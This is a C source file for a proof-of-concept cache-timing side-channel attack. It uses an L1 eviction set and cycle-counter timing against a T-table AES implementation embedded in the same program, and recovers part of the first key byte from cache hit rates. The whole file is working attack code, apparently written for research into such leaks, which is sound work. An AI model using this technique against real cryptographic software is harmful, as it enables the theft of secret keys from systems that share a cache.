/* Phase 2 (fast) - same round-1 AES attack, but with an L1 EVICTION SET instead
 * of a 3 MB thrash. ~1000x faster.
 *
 * Eviction set: addresses 4096 apart share the same L1 set (set index = address
 * bits [11:6], which sit inside the page offset). Touch ~16 such addresses that
 * match the target line's set bits -> target is evicted from L1.
 *
 * Because we only evict L1 (not L2), we calibrate L1/L2/DRAM latencies and put
 * the hit threshold BETWEEN L1 and L2: a "hit" then means "victim loaded this
 * line into L1 during the encryption".
 *
 * Build & run:
 *     gcc -O2 phase2_fast.c -o phase2_fast
 *     taskset -c 1 ./phase2_fast
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

static const uint8_t sbox[256]={
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16};
static const uint8_t Rcon[11]={0,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};

uint32_t Te0[256] __attribute__((aligned(64)));
uint32_t Te1[256],Te2[256],Te3[256];
static uint32_t RK[44];

#define ROTR32(x,n) (((x)>>(n))|((x)<<(32-(n))))
#define GETU32(p) (((uint32_t)(p)[0]<<24)^((uint32_t)(p)[1]<<16)^((uint32_t)(p)[2]<<8)^((uint32_t)(p)[3]))
#define PUTU32(p,v) do{(p)[0]=(uint8_t)((v)>>24);(p)[1]=(uint8_t)((v)>>16);(p)[2]=(uint8_t)((v)>>8);(p)[3]=(uint8_t)(v);}while(0)
static inline uint8_t xtime(uint8_t x){ return (uint8_t)((x<<1)^((x>>7)*0x1b)); }
static void aes_init(void){
    for(int x=0;x<256;x++){ uint8_t s=sbox[x],s2=xtime(s),s3=s2^s;
        uint32_t t=((uint32_t)s2<<24)|((uint32_t)s<<16)|((uint32_t)s<<8)|s3;
        Te0[x]=t; Te1[x]=ROTR32(t,8); Te2[x]=ROTR32(t,16); Te3[x]=ROTR32(t,24);} }
static void aes_set_key(const uint8_t key[16]){
    for(int i=0;i<4;i++) RK[i]=GETU32(key+4*i);
    for(int i=4;i<44;i++){ uint32_t t=RK[i-1];
        if(i%4==0){ t=ROTR32(t,24);
            t=((uint32_t)sbox[(t>>24)&0xff]<<24)^((uint32_t)sbox[(t>>16)&0xff]<<16)^((uint32_t)sbox[(t>>8)&0xff]<<8)^((uint32_t)sbox[t&0xff]);
            t^=(uint32_t)Rcon[i/4]<<24; }
        RK[i]=RK[i-4]^t; } }
static void aes_encrypt(const uint8_t in[16], uint8_t out[16]){
    uint32_t s0,s1,s2,s3,t0,t1,t2,t3;
    s0=GETU32(in)^RK[0]; s1=GETU32(in+4)^RK[1]; s2=GETU32(in+8)^RK[2]; s3=GETU32(in+12)^RK[3];
    for(int r=1;r<10;r++){
        t0=Te0[s0>>24]^Te1[(s1>>16)&0xff]^Te2[(s2>>8)&0xff]^Te3[s3&0xff]^RK[4*r+0];
        t1=Te0[s1>>24]^Te1[(s2>>16)&0xff]^Te2[(s3>>8)&0xff]^Te3[s0&0xff]^RK[4*r+1];
        t2=Te0[s2>>24]^Te1[(s3>>16)&0xff]^Te2[(s0>>8)&0xff]^Te3[s1&0xff]^RK[4*r+2];
        t3=Te0[s3>>24]^Te1[(s0>>16)&0xff]^Te2[(s1>>8)&0xff]^Te3[s2&0xff]^RK[4*r+3];
        s0=t0;s1=t1;s2=t2;s3=t3; }
    t0=((uint32_t)sbox[s0>>24]<<24)^((uint32_t)sbox[(s1>>16)&0xff]<<16)^((uint32_t)sbox[(s2>>8)&0xff]<<8)^sbox[s3&0xff]^RK[40];
    t1=((uint32_t)sbox[s1>>24]<<24)^((uint32_t)sbox[(s2>>16)&0xff]<<16)^((uint32_t)sbox[(s3>>8)&0xff]<<8)^sbox[s0&0xff]^RK[41];
    t2=((uint32_t)sbox[s2>>24]<<24)^((uint32_t)sbox[(s3>>16)&0xff]<<16)^((uint32_t)sbox[(s0>>8)&0xff]<<8)^sbox[s1&0xff]^RK[42];
    t3=((uint32_t)sbox[s3>>24]<<24)^((uint32_t)sbox[(s0>>16)&0xff]<<16)^((uint32_t)sbox[(s1>>8)&0xff]<<8)^sbox[s2&0xff]^RK[43];
    PUTU32(out,t0);PUTU32(out+4,t1);PUTU32(out+8,t2);PUTU32(out+12,t3);
}

static volatile uint8_t g_sink;
static inline uint64_t time_access(const volatile uint8_t *p){
    uint64_t a,b; uint8_t v;
    __asm__ volatile("rdcycle %0":"=r"(a)::"memory");
    v=*p;
    __asm__ volatile("rdcycle %0":"=r"(b):"r"(v):"memory");
    g_sink=v; return b-a;
}

#define PAGE  4096
#define EV_N  16                 /* congruent lines to touch (L1 is 8-way)   */
static uint8_t *evbuf;           /* holds the eviction set                   */
static volatile uint8_t *evset[EV_N];

static void make_evset(const volatile void *target){
    uintptr_t off = (uintptr_t)target & 0xFC0;        /* L1 set bits [11:6]  */
    for(int k=0;k<EV_N;k++) evset[k] = evbuf + off + (size_t)k*PAGE;
}
static inline void evict_l1(void){
    uint8_t s=0;
    for(int rep=0;rep<2;rep++) for(int k=0;k<EV_N;k++) s += *evset[k];
    g_sink=s;
}

static int cmp_u64(const void*a,const void*b){uint64_t x=*(const uint64_t*)a,y=*(const uint64_t*)b;return (x>y)-(x<y);}
static uint64_t calib(const volatile uint8_t *mon,int do_evict,int do_dram,uint8_t *dram){
    enum{C=1500}; static uint64_t s[C];
    for(int i=0;i<C;i++){
        (void)*mon;                                   /* make it resident    */
        if(do_evict) evict_l1();
        if(do_dram){ uint8_t x=0; for(size_t j=0;j<3*1024*1024;j+=64) x+=dram[j]; g_sink=x; }
        s[i]=time_access(mon);
    }
    qsort(s,C,sizeof s[0],cmp_u64);
    return s[C/2];                                    /* median              */
}

#define SAMPLES  4000
#define MON_LINE 0

int main(void){
    aes_init();
    evbuf = NULL;
    if (posix_memalign((void**)&evbuf, PAGE, (size_t)(EV_N+2)*PAGE)) return 1;
    memset(evbuf,1,(size_t)(EV_N+2)*PAGE);
    uint8_t *dram = malloc(3*1024*1024); memset(dram,2,3*1024*1024);

    srand((unsigned)time(NULL));
    uint8_t key[16]; for(int i=0;i<16;i++) key[i]=rand()&0xFF;
    aes_set_key(key);

    const volatile uint8_t *mon=(const volatile uint8_t*)Te0+MON_LINE*64;
    make_evset(mon);

    uint64_t t_l1   = calib(mon,0,0,dram);
    uint64_t t_l2   = calib(mon,1,0,dram);
    uint64_t t_dram = calib(mon,0,1,dram);
    uint64_t thresh = (t_l1 + t_l2)/2;
    if (thresh <= t_l1+2) thresh = t_l1+3;            /* safety floor        */
    printf("latencies (cycles):  L1=%llu  L2=%llu  DRAM=%llu  -> threshold=%llu\n",
        (unsigned long long)t_l1,(unsigned long long)t_l2,
        (unsigned long long)t_dram,(unsigned long long)thresh);
    if (t_l2 <= t_l1+2)
        printf("WARNING: L1 and L2 latencies too close to separate cleanly.\n");

    struct timespec w0,w1; clock_gettime(CLOCK_MONOTONIC,&w0);
    double rate[16];
    for(int n=0;n<16;n++){
        int hits=0;
        for(int s=0;s<SAMPLES;s++){
            uint8_t pt[16],ct[16];
            for(int i=0;i<16;i++) pt[i]=rand()&0xFF;
            pt[0]=(uint8_t)((n<<4)|(rand()&0x0F));
            evict_l1();
            aes_encrypt(pt,ct);
            g_sink ^= ct[0]^ct[7]^ct[15];
            if(time_access(mon) < thresh) hits++;
        }
        rate[n]=(double)hits/SAMPLES;
    }
    clock_gettime(CLOCK_MONOTONIC,&w1);
    double secs=(w1.tv_sec-w0.tv_sec)+(w1.tv_nsec-w0.tv_nsec)/1e9;

    printf("\nhit-rate of Te0 line %d vs top nibble of plaintext byte 0:\n",MON_LINE);
    int best=0;
    for(int n=0;n<16;n++){
        if(rate[n]>rate[best]) best=n;
        int bars=(int)(rate[n]*50);
        printf("n=%X  %.3f  ",n,rate[n]);
        for(int k=0;k<bars;k++) putchar('#');
        putchar('\n');
    }
    int recovered=MON_LINE^best, actual=key[0]>>4;
    printf("\nrecovered k0>>4 = 0x%X   actual = 0x%X   -> %s\n",
           recovered,actual,recovered==actual?"CORRECT":"wrong");
    printf("attack time: %.3f s for %d encryptions (%.0f enc/s)\n",
           secs, 16*SAMPLES, 16*SAMPLES/secs);
    return recovered!=actual;
}
